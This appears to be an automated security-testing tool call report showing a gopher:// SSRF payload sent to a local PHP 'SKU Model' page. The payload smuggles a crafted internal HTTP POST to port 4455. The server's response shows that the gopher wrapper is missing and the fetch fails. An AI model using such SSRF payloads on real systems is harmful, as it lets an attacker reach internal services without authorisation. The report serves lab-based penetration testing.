# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: ssrf_gopher_post_sku_process
- **Call ID**: 3KukbjJeMa44EA80xxQqxINputC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0d%0aHost:%20127.0.0.1:4455%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%2013%0d%0a%0d%0adata=VAL456%0d%0a
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (508 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 257
Content-Type: application/x-www-form-urlencoded

url=gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%2520%2Fsku_process%2520HTTP%2F1.1%250d%250aHost%3A%2520127.0.0.1%3A4455%250d%250aContent-Type%3A%2520application%2Fx-www-form-urlencoded%250d%250aContent-Length%3A%252013%250d%250a%250d%250adata%3DVAL456%250d%250a
[info] remote 127.0.0.1:8081 is open
[info] dns: 583ns, connect: 424.038µs, server: 26.122882ms, total: 27.24005ms
[info] response: HTTP/1.1 200 OK (body size: 1297)
[info] request packet [size:508] saved to /home/djx/yakit-projects/temp/http-request-3805081840.txt
[info] response packet [size:1496] saved to /home/djx/yakit-projects/temp/http-response-2564353550.txt
[info] response packet (1496 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 13:01:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1297

<br />
<b>Warning</b>:  file_get_contents(): Unable to find the wrapper &quot;gopher&quot; - did you forget to enable it when you configured PHP? in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<br />
<b>Warning</b>:  file_get_contents(gopher://skumodel:4455/_POST%20/sku_process%20HTTP/1.1%0d%0aHost:%20skumodel:4455%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%2013%0d%0a%0d%0adata=VAL456%0d%0a): Failed to open stream: No such file or directory in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0d%0aHost:%20127.0.0.1:4455%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%2013%0d%0a%0d%0adata=VAL456%0d%0a" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.19.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
